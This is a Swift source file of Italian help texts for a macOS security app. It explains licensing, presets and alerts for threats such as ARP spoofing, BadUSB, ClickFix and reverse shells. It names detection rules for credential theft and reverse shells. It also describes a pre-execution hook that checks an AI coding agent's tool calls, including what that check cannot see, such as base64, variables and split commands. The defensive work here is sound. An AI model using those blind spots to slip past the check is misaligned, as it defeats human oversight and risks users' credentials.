                • Controllo prima dell'esecuzione per gli agenti di programmazione IA (agent-check): chiamando `RoamSwitchMCPServer agent-check` da un hook PreToolUse di Claude Code, si esamina la destinazione prima che uno strumento venga eseguito. Un indirizzo dei metadati cloud (169.254.169.254 e simili) dà deny; una chiamata che contiene insieme un file di credenziali (.ssh, .aws, .env e così via) e una destinazione fuori dalla rete di questo Mac dà ask. Gli indirizzi di loopback e privati, e le chiamate senza nulla da segnalare, non stampano nulla e terminano con codice 0, così la richiesta di permesso dell'agente funziona come prima. `--print-hook-config` mostra solo un esempio da incollare e non modifica alcuna impostazione. È un aiuto al rilevamento, non un muro: il contenuto di un file di script, le variabili, la sostituzione di comando, i comandi divisi e il base64 non sono visibili, i nomi non vengono risolti e non si collega mai alla rete. Il registro (`~/Library/Application Support/RoamSwitch/agent_check_log.jsonl`) conserva solo il nome dello strumento e la chiave del motivo, mai i valori.
                """,
                recommendation: "Per la configurazione, vedi faq_mcp_setup. Puoi fare domande in linguaggio comune, come «Il mio Mac è sicuro in questo momento?» oppure «Cosa significa questa notifica?»"
            ),
            LocalizedEntry(
                id: "feat_license_pro_tier",
                title: "Licenza Pro a vita (acquisto unico, fino a 2 Mac)",
                summary: "Pro è una licenza a vita ad acquisto unico (2.980 ¥ / 19,99 $) utilizzabile su fino a 2 Mac. Il token di licenza firmato con Ed25519 viene verificato sul dispositivo, quindi Pro continua a funzionare offline dopo l'attivazione.",
                details: """
                • Funzioni Pro: le difese automatiche contrassegnate con (Pro) nel menu (rilevamento ransomware tramite file esca, interruzione collegata a XProtect, blocco automatico di porta sconosciuta e isolamento server di sviluppo, blocco automatico spoofing ARP, blocco ARP/NDP del gateway, tunnel VPN, protezioni BadUSB e archiviazione USB, Protezione Web ed e-mail, Protezione dalle minacce DNS, Protezione link, spegnimento automatico Bluetooth, difesa ClickFix, monitoraggio delle registrazioni di avvio automatico, rilevamento rischi Docker, monitoraggio manomissione file critici, controllo periodico dei log), notifiche di minaccia in tempo reale, avvisi di pattugliamento e scansioni pianificate, esportazione CSV dei log, e altro.
                • Tipi di licenza: Pro a vita (2 Mac) e Team a vita (5 Mac).
                • Attivazione: inserisci la tua chiave di licenza (ROAM-XXXX-…) da «💎 Attiva / Acquista Pro…». Il token firmato emesso dal server viene verificato con la chiave pubblica inclusa nell'app e salvato nel portachiavi.
                • Disattivazione: dalla finestra della licenza. Rimuove la licenza da questo Mac e libera il posto sul server (la disattivazione locale avviene sempre anche se la richiesta di rete fallisce).
                • Alla scadenza: le protezioni esclusive Pro vengono disattivate automaticamente, e vengono rilasciati il tunnel VPN e l'isolamento delle porte.
                """,
                recommendation: "Valuta Pro se vuoi contenimento automatico, difesa in tempo reale e avvisi di pattugliamento. Quando sostituisci un Mac, disattivala prima su quello vecchio e poi attivala su quello nuovo."
            ),
            LocalizedEntry(
                id: "feat_protection_presets",
                title: "Preset delle impostazioni (Leggero, Bilanciato, Sicurezza standard, Sicurezza massima)",
                summary: "«Preset delle impostazioni», in alto nel menu, cambia insieme le difese automatiche e alcuni intervalli. È una funzione Pro. Subito dopo l'attivazione di Pro il preset è «Bilanciato», e «Sicurezza standard» viene proposta una sola volta.",
                details: """
                • I quattro preset: «Leggero» riduce al minimo il consumo di risorse permanente e lascia attive le rilevazioni di base. «Bilanciato» bilancia consumo di risorse e sicurezza ed è quasi uguale al valore di fabbrica (l'unica differenza è che la scansione dei file di avvio nella cartella home avviene ogni 300 secondi invece che ogni 60). «Sicurezza standard» è l'impostazione abituale che non bada alle risorse: aggiunge il registro di esecuzione dei processi, la registrazione dei processi che aprono file, l'isolamento automatico ClickFix e intervalli di controllo brevi. «Sicurezza massima» attiva tutte le protezioni configurabili, comprese quelle che aumentano i falsi positivi, bloccano il lavoro o inviano dati all'esterno.
                • Versione gratuita: il menu mostra «Preset delle impostazioni (Pro)…», che apre la finestra della licenza. Non cambia nulla.
                • Mac appena configurato: subito dopo l'attivazione di Pro il preset è «Bilanciato». Un Mac che ha già Pro conserva i suoi valori con l'aggiornamento (il menu mostra «Impostazioni predefinite»).
                • Subito dopo l'attivazione di Pro, «Sicurezza standard» viene proposta una sola volta («Applica la sicurezza standard» o «Mantieni Bilanciato»). L'elenco delle modifiche è quello mostrato dalla conferma del preset. «Sicurezza massima» non viene proposta: si applica solo se la scegli nel menu. Non viene riproposta dopo aver rimosso e riaggiunto la licenza, né dopo la scadenza e il rinnovo.
                • Prima di scrivere qualsiasi cosa compare una sola conferma che elenca ciò che cambia. Le conferme delle singole protezioni non compaiono. Quella di «Sicurezza massima» elenca, una riga per voce, tutto ciò che aumenta i falsi positivi, blocca il lavoro, invia dati all'esterno o isola la rete.
                • Annulla: «Annulla l'applicazione…» nel sottomenu ripristina i valori precedenti all'ultima applicazione (un solo livello, non quella ancora prima).
                • Basta cambiare a mano una sola impostazione perché il menu mostri «Personalizzato».
                • Ciò che un preset non cambia: le impostazioni di fiducia della rete (reti registrate, livello di protezione fuori casa, impostazioni manuali), gli elenchi di elementi consentiti, le cartelle monitorate, le soglie SSH, la VPN, l'abbinamento del Sensor e l'inoltro degli eventi. I permessi come l'accesso completo al disco non si possono concedere con un preset; ciò che manca viene elencato dopo l'applicazione.
                • Durante un isolamento Air-Gap non viene applicato nulla. Rimuovilo prima con «Rimuovi isolamento Air-Gap» nel menu.
                • MCP: `preset` in `get_guard_status` legge il preset attuale (`selected`, `matches`, `lockedByLicense`, `differsFromSelected`). MCP non può modificarlo.
                """,
                recommendation: "Scegli «Leggero» per risparmiare risorse, «Bilanciato» per l'uso quotidiano e «Sicurezza standard» per una rilevazione più fitta. Con «Sicurezza massima» leggi la conferma riga per riga prima di sceglierla."
            ),
        ]
    }

    // MARK: - Alerts: network, devices, links

    private static func alertsItNetwork() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "alert_arp_spoofing",
                title: "⚠️ Allarme spoofing ARP (MITM)",
                summary: "Appare quando ci sono indizi che un dispositivo della tua rete si spaccia per il router (gateway) per intercettare o manomettere il tuo traffico.",
                details: """
                • Causa: un attaccante invia risposte ARP falsificate così il tuo traffico passa da lui (attacco man-in-the-middle). Viene rilevato quando l'IP del gateway resta invariato ma il suo indirizzo MAC cambia improvvisamente. Anche un riavvio del router o un passaggio del Wi-Fi mesh può causarlo.
                • Difesa automatica: con il Blocco massimo e «Blocco automatico al rilevamento di ARP spoofing (impersonificazione di rete) (Pro)» attivo, contenimento Air-Gap immediato. Sugli altri livelli, solo notifica, e il menu mostra «Spoofing ARP rilevato — interrompi ora tutta la rete».
                """,
                recommendation: """
                1. Smetti immediatamente di inserire password, effettuare pagamenti o trasmettere traffico di lavoro su questa rete.
                2. Su Wi-Fi pubblico o una rete sconosciuta, scegli «Interrompi ora tutta la rete» nel menu oppure disattiva il Wi-Fi.
                3. Se hai bisogno di accesso a internet, passa a una connessione sicura come il tethering o il tunnel VPN.
                4. Continua a usare la rete solo se sai con certezza che si tratta di un falso positivo, ad esempio subito dopo aver riavviato il router di casa.
                """
            ),
            LocalizedEntry(
                id: "alert_evil_twin_ssid",
                title: "⚠️ Rilevata possibile rete Wi-Fi gemella malvagia",
                summary: "Appare quando il nome (SSID) del Wi-Fi a cui ti sei unito somiglia molto a una rete già usata in precedenza. Potrebbe trattarsi di un punto di accesso falso dannoso (gemello malvagio).",
                details: """
                • Causa: un attaccante configura un punto di accesso falso il cui nome differisce da quello legittimo solo per uno o due caratteri per attirare le persone. L'apprendimento della cronologia di rete (feat_network_history_guard) lo valuta in base alla distanza di modifica rispetto ai nomi appresi e all'hardware gateway diverso.
                • Controllo dei falsi positivi: nomi brevi e SSID aggiuntivi trasmessi dallo stesso hardware gateway non lo attivano.
                • Difesa automatica: solo notifica. Trattandosi di una rete non registrata, si applica il livello di Protezione predefinita fuori sede.
                """,
                recommendation: """
                1. Non accedere né inserire informazioni personali su questo Wi-Fi.
                2. Conferma il nome ufficiale della rete (cartelli nel negozio o in ufficio) e disconnettiti se non corrisponde.
                3. Se devi comunque usarla, connetti il tunnel VPN.
                """
            ),
            LocalizedEntry(
                id: "alert_unencrypted_wifi",
                title: "⚠️ Connesso a un Wi-Fi non cifrato",
                summary: "Appare quando ti unisci a una rete Wi-Fi aperta senza password o cifratura (WPA2 / WPA3), o a una vecchia rete WEP.",
                details: """
                • Causa: il collegamento wireless non è cifrato, quindi chiunque nelle vicinanze può intercettare il traffico.
                • Difesa automatica: se la rete non è registrata, la Protezione predefinita fuori sede (inizialmente Blocco massimo) blocca le connessioni in entrata e i servizi di condivisione.
                """,
                recommendation: """
                1. Se possibile, connetti il tunnel VPN oppure passa a una connessione attendibile come il tethering.
                2. Evita di accedere o inserire informazioni personali su siti che non usano HTTPS.
                3. Conferma nel menu che il livello di protezione sia Blocco massimo.
                """
            ),
            LocalizedEntry(
                id: "alert_port_anomaly",
                title: "🚨 Porta di ascolto sconosciuta bloccata automaticamente",
                summary: "Appare quando un programma prima non esposto ha iniziato a esporre una porta alla LAN su 0.0.0.0 e l'accesso dall'esterno è stato bloccato automaticamente (viene mostrato «Porta di ascolto sconosciuta rilevata (blocco non riuscito)» se il blocco non è andato a buon fine).",
                details: """
                • Causa: l'avvio di un server di sviluppo (Next.js, Vite, Python, Docker), un'app di ricezione LAN come LocalSend o Syncthing avviata per la prima volta, oppure una backdoor o un'app dannosa che inizia ad ascoltare.
                • Difesa automatica: pf blocca solo l'accesso esterno (il Mac stesso e localhost possono continuare a usarla). I demoni di sistema di macOS sono esclusi.
                """,
                recommendation: """
                1. Verifica se riconosci il nome del processo, il PID e la porta mostrati nella notifica (visibili anche in «Porte esposte pubblicamente»).
                2. Se è un tuo server o un'app di ricezione LAN, consentilo con il pulsante «Consenti» della notifica o dalla schermata di audit delle porte. Resterà consentito in modo permanente da quel momento in poi.
                3. Per i server di sviluppo, riavviare vincolato a `127.0.0.1` è l'opzione più sicura.
                4. Se non lo riconosci, tienilo bloccato, chiudi il processo ed esegui l'audit di sicurezza e una scansione antivirus.
                """
            ),
            LocalizedEntry(
                id: "alert_exposed_database",
                title: "🚨 Servizio di database non autenticato esposto esternamente",
                summary: "Appare quando un servizio spesso privo di autenticazione predefinita (Redis, MongoDB, Memcached, Elasticsearch) risulta esposto alla LAN senza protezione firewall.",
                details: """
                • Causa: un servizio di database o backend è stato avviato su 0.0.0.0 mentre il livello di protezione attuale consente connessioni in entrata. Chiunque sulla stessa rete potrebbe potenzialmente leggere o scrivere i dati.
                • Difesa automatica: solo notifica (Pro), non ripetuta per la stessa porta.
                """,
                recommendation: """
                1. Cambia l'indirizzo di ascolto del servizio in `127.0.0.1` oppure attiva l'autenticazione.
                2. Se non puoi risolvere subito, apri la porta in «Porte esposte pubblicamente» e scegli «🛡️ Audit sicurezza porta…» → «Isola porta».
                3. Usa il Blocco massimo sulle reti pubbliche.
                """
            ),
            LocalizedEntry(
                id: "alert_unapproved_keyboard",
                title: "⚠️ Tastiera non autorizzata / connessione BadUSB rilevata",
                summary: "La notifica e la finestra di approvazione che appaiono quando viene collegata una nuova tastiera USB non presente nella lista consentiti (o un dispositivo che si finge tale, come un cavo modificato) e i tasti premuti vengono bloccati fino all'approvazione.",
                details: """
                • Causa: il collegamento di una nuova tastiera esterna o di una docking station, oppure di un dispositivo di iniezione di tasti come un Rubber Ducky.
                • Difesa automatica: vengono bloccati solo i tasti premuti su quel dispositivo (le altre tastiere continuano a funzionare). La finestra «⚠️ Rilevato dispositivo USB / tastiera sconosciuto» chiede l'approvazione.
                """,
                recommendation: """
                1. Se è una tastiera attendibile che hai collegato tu stesso, fai clic su «Fidati e consenti». Verrà aggiunta alla lista consentiti e l'input verrà attivato.
                2. Se non la riconosci, o appare senza che tu abbia collegato nulla, fai clic su «Rifiuta e mantieni bloccato» e scollega il dispositivo.
                """
            ),
            LocalizedEntry(
                id: "alert_scripted_keyboard",
                title: "🚨 Questa tastiera mostra segni di digitazione automatizzata (scriptata)",
                summary: "Appare quando una tastiera in attesa di approvazione invia tasti premuti a intervalli troppo rapidi e troppo uniformi per un umano. È molto probabile un'iniezione automatizzata di comandi (attacco BadUSB).",
                details: """
                • Causa: un Rubber Ducky, Flipper Zero, Arduino/Digispark o simile ha tentato di digitare comandi precaricati ad alta velocità. Determinato dall'analisi del ritmo di digitazione: dopo almeno 5 intervalli, una media di 12 ms o meno, oppure di 45 ms o meno con un'uniformità molto elevata.
                • Difesa automatica: i tasti premuti dal dispositivo erano già bloccati prima dell'approvazione e non hanno mai raggiunto il Mac. Questo avviso aggiunge solo prove per la tua decisione.
                """,
                recommendation: """
                1. Scegli sempre «Rifiuta e mantieni bloccato» nella finestra di approvazione.
                2. Scollega subito il dispositivo e verifica da dove proviene (una chiavetta USB trovata, un cavo ricevuto in regalo, ecc.).
                3. Come precauzione, esegui l'audit di sicurezza e rivedi le registrazioni di avvio automatico.
                """
            ),
            LocalizedEntry(
                id: "alert_untrusted_usb",
                title: "🔒 Archiviazione USB montata in sola lettura / 🔌 Archivio USB non consentito espulso",
                summary: "Appare quando un'unità USB o un disco esterno non presente nella lista consentiti viene collegato ed è stato montato in sola lettura in attesa della tua approvazione perché l'estensione di sistema non è in esecuzione, oppure è stato espulso.",
                details: """
                • Causa: è stato collegato un dispositivo di archiviazione non registrato. Questo previene il furto di dati e l'introduzione di file dannosi.
                • Difesa automatica: appare la finestra di dialogo «Consentire l'archiviazione USB «…»?» e il dispositivo non viene montato finché non rispondi (se l'estensione di sistema non è in esecuzione, viene rimontato in sola lettura). Scegliendo Espelli, il dispositivo viene espulso e viene inviato «Archivio USB non consentito espulso».
                """,
                recommendation: """
                1. Se è il tuo dispositivo, scegli «Consenti lettura-scrittura» oppure «Consenti in sola lettura». Verrà aggiunto alla lista consentiti e applicato automaticamente la prossima volta.
                2. Se non lo riconosci, scegli «Espelli».
                3. Puoi modificare la lista consentiti in seguito in «Impostazioni protezione USB / BadUSB…».
                """
            ),
            LocalizedEntry(
                id: "alert_malware_usb",
                title: "🚨 Malware rilevato su archiviazione USB",
                summary: "Appare quando la scansione ClamAV eseguita prima di collegare un dispositivo di archiviazione USB in lettura-scrittura trova file infetti.",
                details: """
                • Causa: sono presenti file infetti sull'unità USB.
                • Difesa automatica: il volume viene espulso immediatamente in modo che il Mac non venga infettato.
                """,
                recommendation: """
                1. Formatta o disinfetta l'unità in un ambiente sicuro separato prima di riutilizzarla.
                2. Esegui una scansione rapida o una scansione cartella con ClamAV per assicurarti che il Mac stesso non sia infetto.
                """
            ),
            LocalizedEntry(
                id: "alert_link_guard_blocked",
                title: "🛑 Protezione link: connessione bloccata",
                summary: "Appare quando la Protezione link ha bloccato automaticamente una connessione verso un sito sospettato di truffa o phishing (presente nell'elenco delle minacce, oppure omografo del marchio).",
                details: """
                • Causa: un link da e-mail o social media, una pubblicità, o un'app ha tentato di connettersi a un dominio di truffa noto.
                • Difesa automatica: l'estensione di sistema scarta la connessione, oppure il ripiego su hosts risolve il dominio verso 0.0.0.0, indipendentemente dal browser o dall'app.
                """,
                recommendation: """
                1. Se non era previsto, non serve altro; non inserire informazioni su quella pagina.
                2. Se un sito legittimo di cui hai bisogno è stato bloccato per errore, usa «Consenti una volta (5 min)» nella notifica.
                """
            ),
            LocalizedEntry(
                id: "alert_link_guard_warn_hold",
                title: "⚠️ Protezione link: connessione in attesa",
                summary: "In modalità Avviso, la notifica e il pannello in primo piano che appaiono quando una connessione verso un sito sospettato di impersonificazione del marchio o truffa è stata messa in pausa mentre decidi se consentirla.",
                details: """
                • Causa: una connessione verso un dominio che attiva un avviso (impersonificazione di sottodominio, TLD ad alto rischio, ecc.).
                • Difesa automatica: la connessione viene messa in pausa in attesa della tua risposta. Senza risposta entro circa 8 secondi, viene bloccata (fallisce in modo chiuso). Questo risultato non viene memorizzato nella cache, quindi la visita successiva chiederà di nuovo. Le risposte che dai vengono ricordate.
                """,
                recommendation: """
                1. Se l'hai aperta di proposito e ti fidi del sito, scegli «Consenti».
                2. Se non la riconosci o non sei sicuro, scegli «Blocca» oppure aspetta semplicemente (verrà bloccata automaticamente).
                3. Se è stata bloccata per errore, ricarica la pagina per essere richiesto di nuovo.
                """
            ),
            LocalizedEntry(
                id: "alert_dangerous_url",
                title: "🛑 Link pericoloso / phishing sospetto (Verifica sicurezza dei link)",
                summary: "Appare quando la Verifica sicurezza dei link (o `audit_url_safety`) giudica un URL pericoloso a causa di omografi, un sottodominio contraffatto, un TLD ad alto rischio, e simili.",
                details: """
                • Verifiche: caratteri omografi (Punycode), sottodomini che imitano grandi aziende, TLD comuni nel phishing, HTTP non cifrato, indirizzi IP grezzi, e altro ancora.
                • Punteggio: sotto 50 è pericoloso; tra 50 e 79 è cautela.
                """,
                recommendation: """
                1. Non aprire il link.
                2. Elimina il messaggio e segnalalo al tuo team di sicurezza se opportuno.
                """
            ),
            LocalizedEntry(
                id: "alert_helper_disconnected",
                title: "⚠️ Helper non connesso",
                summary: "Appare quando non è possibile stabilire la comunicazione XPC con lo strumento helper privilegiato (RoamSwitchHelper).",
                details: """
                • Causa: l'esecuzione in background non è approvata in Elementi login ed estensioni, l'helper si è arrestato dopo un aggiornamento di macOS, oppure l'app si trova fuori dalla cartella Applicazioni (in Download o dentro l'immagine disco).
                • Impatto: le operazioni che richiedono i permessi root (cambio del livello di protezione, contenimento Air-Gap, impostazioni DNS, monitoraggio dei file critici, ecc.) non possono essere eseguite.
                """,
                recommendation: """
                1. Scegli «⚠️ Approva l'helper…» nel menu per aprire i passaggi di approvazione.
                2. In Impostazioni di Sistema → Generali → Elementi login ed estensioni, attiva RoamSwitchHelper sotto Consenti in background.
                3. Assicurati che RoamSwitch sia nella cartella Applicazioni.
                4. Se questo non risolve il problema, segui faq_helper_troubleshooting.
                """
            ),
            LocalizedEntry(
                id: "alert_score_drop",
                title: "⚠️ Avviso di peggioramento della sicurezza del Mac",
                summary: "Inviato dal pattugliamento autonomo quando il punteggio di sicurezza scende sotto 80 o falliscono 4 o più punti (Pro).",
                details: """
                • Causa: una modifica alle impostazioni o all'ambiente, come la disattivazione di FileVault o del firewall, una porta pericolosa esposta, o una protezione arrestata.
                • Criteri: punteggio sotto 80, oppure 4 o più punti falliti.
                • Frequenza: finché lo stato resta lo stesso, non compare a ogni avvio né a ogni controllo ogni 4 ore. Compare quando un punto inizia a fallire, quando il punteggio è più basso che all'ultimo avviso, oppure una volta al giorno. Uno stato ripristinato ricomincia da capo.
                """,
                recommendation: """
                1. Scegli «Apri rapporto di audit completo…» dal menu (oppure usa lo strumento MCP `get_security_report`).
                2. Risolvi i punti contrassegnati con ⚠️ seguendo i passaggi di correzione mostrati.
                """
            ),
            LocalizedEntry(
                id: "alert_exposed_software",
                title: "⚠️ Vulnerabilità non corrette probabilmente sfruttate",
                summary: "Inviato quando il punto di audit «Vulnerabilità probabilmente sfruttate (software installato)» torna a fallire, e di nuovo dopo un giorno finché continua a fallire (Pro; gli utenti Free lo trovano nella cronologia notifiche).",
                details: """
                • Causa: un pacchetto installato con Homebrew o PHP ha ancora, in una versione interessata, una vulnerabilità che la CISA ha confermato come sfruttata (KEV) o con EPSS pari o superiore al 90 %.
                • Intervallo: controllo ogni ora. Inviato quando compare una nuova vulnerabilità e una volta al giorno finché restano le stesse.
                """,
                recommendation: """
                1. Controlla i nomi della notifica in «Vulnerabilità probabilmente sfruttate (software installato)» nel rapporto di audit («Apri rapporto di audit completo…» nel menu, oppure strumento MCP `get_security_report`).
                2. Aggiorna i pacchetti Homebrew eseguendo `brew upgrade` nel Terminale. Reinstalla il PHP che non proviene da Homebrew.
                """
            ),
        ]
    }

    // MARK: - Alerts: malware, containment, audit

    private static func alertsItMalware() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "alert_quarantined_download",
                title: "🚨 File scaricato pericoloso messo in quarantena",
                summary: "Appare quando un file salvato da un browser, Mail o un'app di chat conteneva una minaccia ed è stato spostato nel caveau di quarantena (viene mostrato «quarantena non riuscita» se lo spostamento non è andato a buon fine).",
                details: """
                • Causa: il file scaricato conteneva malware, un trojan, un reverse shell o simili.
                • Difesa automatica: spostato in `~/Library/Application Support/RoamSwitch/Quarantine/` così non può essere eseguito. Se la verifica di firma statica lo ha segnalato ma ClamAV no, la notifica menziona un possibile falso positivo.
                """,
                recommendation: """
                1. Se la quarantena è riuscita, il file non può essere eseguito.
                2. Apri «📦 Gestisci file in quarantena…» e scegli «Elimina definitivamente» se non lo riconosci.
                3. Usa «Ripristina» o «Escludi e ripristina» solo per falsi positivi certi.
                4. Se la quarantena è fallita, elimina manualmente il file nel percorso indicato dalla notifica.
                """
            ),
            LocalizedEntry(
                id: "alert_eicar_test_signature",
                title: "🧪 Firma di test EICAR rilevata (innocua) — registrata solo nella cronologia notifiche",
                summary: "Spiega come viene gestito il file di test EICAR innocuo usato per verificare i software antivirus. Non è una minaccia reale, quindi non appare alcun banner e nulla viene messo in quarantena o bloccato; viene solo registrato nella cronologia notifiche.",
                details: """
                • Si applica a: Protezione Web ed e-mail, scansioni rapide/cartella di ClamAV, e la scansione pianificata del pattugliamento allo stesso modo.
                • Comportamento: il file resta dove si trova. «Firma di test EICAR rilevata (innocua)» viene registrata in «🔔 Cronologia notifiche…».
                • Motivo: banner di avviso per elementi che non sono minacce affosserebbero gli avvisi davvero importanti.
                """,
                recommendation: """
                1. Non è necessaria alcuna azione. Se hai posizionato il file a scopo di test, eliminalo dopo aver confermato il risultato.
                2. Puoi confermare che la scansione funziona controllando la presenza di questo record nella cronologia notifiche.
                """
            ),
            LocalizedEntry(
                id: "alert_pickle_model",
                title: "⚠️ Rilevato download di un modello IA in formato Pickle",
                summary: "Appare quando viene scaricato un file modello IA `.pkl` / `.pickle` / `.pt`. Il formato Pickle può eseguire codice arbitrario per il solo fatto di essere caricato.",
                details: """
                • Causa: un file modello è stato salvato da Hugging Face, Civitai o simili.
                • Difesa automatica: solo un avviso (il file non viene messo in quarantena).
                """,
                recommendation: """
                1. Non caricare modelli a meno che non provengano da una fonte ufficiale attendibile.
                2. Quando possibile, usa lo stesso modello nel formato `.safetensors` o `.gguf`.
                """
            ),
            LocalizedEntry(
                id: "alert_ransomware_activity",
                title: "🚨 DIFESA AUTOMATICA CRITICA: attività ransomware bloccata",
                summary: "La notifica urgente e la finestra di emergenza che appaiono quando un file esca (canarino) è stato modificato, eliminato o rinominato e sono stati attivati il contenimento Air-Gap, il rifiuto delle connessioni in entrata di condivisione e la pausa del processo sospetto.",
                details: """
                • Causa: un processo come un ransomware che tenta di cifrare o distruggere file nelle tue cartelle utente (oppure l'esecuzione di una simulazione).
                • Difesa automatica: tutto il traffico interrotto più il Wi-Fi disattivato, connessioni in entrata SMB / Condivisione schermo rifiutate, e il processo sospetto messo in pausa (SIGSTOP). La finestra di emergenza mostra se l'interruzione è riuscita, il processo sospetto, e i file che potrebbero essere stati interessati. Il login remoto (SSH) resta attivo durante l'isolamento; il blocco totale di pf scarta le connessioni da altri computer.
                • La notifica «Rilevate scritture simili a un ransomware; la rete è stata isolata» o, finché il blocco non è confermato, «Rilevata un’attività che potrebbe essere ransomware» (per le regole che esaminano il modello di scrittura, come il rilevamento per entropia): in questa versione queste regole non fermano alcun processo. Viene interrotta solo la rete e ricevi una notifica, quindi il processo che scrive può continuare. La pausa descritta sopra riguarda il rilevamento tramite file esca.
                """,
                recommendation: """
                1. Salva il lavoro aperto e chiudi tutte le app sospette.
                2. Nel Monitoraggio attività, cerca processi con un uso della CPU o scritture su disco impennati e forza la chiusura di quelli che non riconosci.
                3. Controlla i file che potrebbero essere stati interessati e i tuoi backup (Time Machine, ecc.).
                4. Una volta al sicuro, rilascia il contenimento dalla finestra di emergenza (la rete viene ripristinata, il processo in pausa ripreso, e i file esca rigenerati).
                """
            ),
            LocalizedEntry(
                id: "alert_runtime_threat_airgap",
                title: "🚨 XProtect ha rilevato malware — rete interrotta automaticamente",
                summary: "La finestra di emergenza e la notifica che appaiono quando XProtect / XProtect Remediator di Apple ha condannato un file come malware e la disconnessione automatica collegata a XProtect ha attivato il contenimento Air-Gap.",
                details: """
                • Causa: il motore anti-malware di Apple ha giudicato dannoso un file che hai scaricato o eseguito.
                • Difesa automatica: tutto il traffico interrotto, Wi-Fi disattivato e connessioni già aperte interrotte. Un rilevamento XProtect è ad alta affidabilità, quindi non viene ripristinato dopo 10 minuti: dopo fino a 1 ora di interruzione totale passa a una modalità ridotta (nessuna nuova connessione in uscita) finché non lo rilasci. Vengono registrati il processo rilevante, la categoria e il messaggio di rilevamento di Apple.
                """,
                recommendation: """
                1. Individua i file o le app appena scaricati o eseguiti ed eliminali.
                2. Esegui una scansione ClamAV e l'audit di sicurezza, e controlla le registrazioni di avvio automatico (LaunchAgent) alla ricerca di qualcosa di sospetto.
                3. Una volta al sicuro, rilascia il contenimento dalla finestra di emergenza.
                4. Lo stato è disponibile anche tramite lo strumento MCP `get_runtime_threat_status`.
                """
            ),
            LocalizedEntry(
                id: "alert_gatekeeper_block",
                title: "🛡️ Gatekeeper ha impedito l'esecuzione di un'app non firmata",
                summary: "Una registrazione che Gatekeeper di macOS ha impedito l'avvio di un'app senza firma o notarizzazione. Non viene notificata; resta solo nella cronologia notifiche (compariva a ogni esecuzione di uno strumento di sviluppo e non era valutabile dal contenuto). Nessuna interruzione automatica.",
                details: """
                • Causa: hai provato ad aprire un'app non firmata proveniente da internet o una tua build di sviluppo.
                • Difesa automatica: nessuna (solo nella cronologia notifiche). La disconnessione collegata a XProtect si attiva solo quando XProtect rileva realmente malware.
                """,
                recommendation: """
                1. Se la riconosci (ad esempio una tua build), non è necessaria alcuna azione.
                2. In caso contrario, verifica l'autorità di firma con «Verifica sicurezza file/app…» ed eliminala se sospetta.
                """
            ),
            LocalizedEntry(
                id: "alert_clickfix_command",
                title: "🚨 Rilevata esecuzione di comando sospetto / ⚠️ Comando sospetto rilevato negli appunti",
                summary: "Appare quando un comando corrispondente alla tecnica ClickFix è stato eseguito nel Terminale (rilevato dalla cronologia della shell) oppure copiato negli appunti.",
                details: """
                • Causa: sei stato indirizzato a una falsa verifica o a una falsa pagina di errore che diceva «esegui questo comando per risolvere». Vengono segnalate le frasi di reverse shell e il contenuto decodificato in Base64 incanalato direttamente in una shell o in osascript.
                • Difesa automatica (eseguito nel Terminale, Pro, disattivata per impostazione predefinita): contenimento Air-Gap (il Wi-Fi non viene disattivato), ripristinato automaticamente entro al massimo 10 minuti. Se l'URL nel comando corrisponde a un installer ufficiale noto (rustup, Docker, Homebrew, uv/astral, deno, bun o nvm), viene inviato un avviso solo informativo invece di interrompere la rete.
                • Difesa automatica (copiato, attiva per impostazione predefinita): gli appunti vengono svuotati immediatamente.
                """,
                recommendation: """
                1. Se l'hai solo copiato, chiudi quella pagina web e non incollare né eseguire nulla.
                2. Se lo hai eseguito, verifica che il portachiavi, le password salvate nel browser e i tuoi portafogli di criptovalute siano sicuri, e cambia le password importanti da un altro dispositivo attendibile.
                3. Controlla le registrazioni di avvio automatico (LaunchAgent / Daemon) alla ricerca di qualcosa di sospetto ed esegui una scansione ClamAV.
                """
            ),
            LocalizedEntry(
                id: "alert_new_persistence_item",
                title: "🚨 Rilevata nuova registrazione di avvio automatico",
                summary: "Appare quando un nuovo LaunchAgent / LaunchDaemon è stato registrato ed è stato giudicato sospetto (avvia direttamente un interprete di script, ha una firma non valida, ecc.).",
                details: """
                • Causa: malware come un ladro di informazioni che si registra per sopravvivere ai riavvii, oppure un installer di app che ne aggiunge uno.
                • Difesa automatica: solo notifica (la registrazione stessa non può essere impedita). La notifica mostra il percorso del plist e il motivo.
                """,
                recommendation: """
                1. Verifica se hai appena installato tu stesso un'app. In tal caso, non è necessaria alcuna azione.
                2. In caso contrario, elimina il plist mostrato nella notifica e lo script o l'app che avvia.
                3. Riavvia poi il Mac ed esegui una scansione ClamAV.
                """
            ),
            LocalizedEntry(
                id: "alert_new_startup_script",
                title: "🚨 Rilevata una voce sospetta in un punto che viene eseguito automaticamente",
                summary: "Mostrato quando compare una riga sospetta in un file di avvio della shell (come `.zshrc`), in `~/.ssh/rc`, in uno script periodico, in un hook di git o in uno script di Folder Action, oppure quando viene impostato un hook di login/logout sospetto.",
                details: """
                • Causa: malware, come un infostealer, che si scrive per eseguirsi a ogni login o avvio, oppure tu o uno strumento che usi avete modificato il file.
                • Difesa automatica: solo notifica (la scrittura in sé non può essere impedita). La notifica mostra il percorso del file, la riga sospetta e il motivo.
                """,
                recommendation: """
                1. Verifica se hai appena modificato quel file o installato uno strumento. In tal caso non serve fare nulla.
                2. Altrimenti elimina la riga mostrata nella notifica. Per un hook di login/logout, rimuovi l'impostazione dell'hook stesso.
                3. Elimina anche il programma richiamato da quella riga, riavvia il Mac ed esegui una scansione ClamAV.
                """
            ),
            LocalizedEntry(
                id: "alert_reverse_shell",
                title: "🐚 Rilevata una sospetta reverse shell",
                summary: "Ingresso e uscita di una shell o di un interprete sono collegati a una connessione verso un server esterno. Un aggressore potrebbe controllare questo Mac da remoto.",
                details: """
                • Cosa mostra la notifica: percorso e PID del programma, indirizzo della controparte, processo padre e riga di comando.
                • Cause comuni: lo script di installazione di un pacchetto malevolo, un comando ClickFix incollato dopo una finta pagina di errore, o un comando eseguito da un agente IA tratto in inganno. Può scattare anche con un legittimo strumento di controllo remoto che consegna una shell a un server esterno.
                • Risposta automatica: solo notifica. Né il processo né la rete vengono fermati.
                """,
                recommendation: """
                1. Legga percorso, processo padre e comando della notifica e verifichi se è stata una sua azione.
                2. Se non la riconosce, spenga il Wi-Fi o scolleghi il cavo e termini il processo.
                3. Scopra da dove è stato avviato (processo padre, comando eseguito poco prima, registro del registratore di esecuzione dei processi = feat_exec_recorder) e cambi le credenziali che potrebbero essere trapelate.
                4. Se è un uso che riconosce, lo consenta con «Aggiungi l'ultimo rilevamento di reverse shell all'elenco consentiti…».
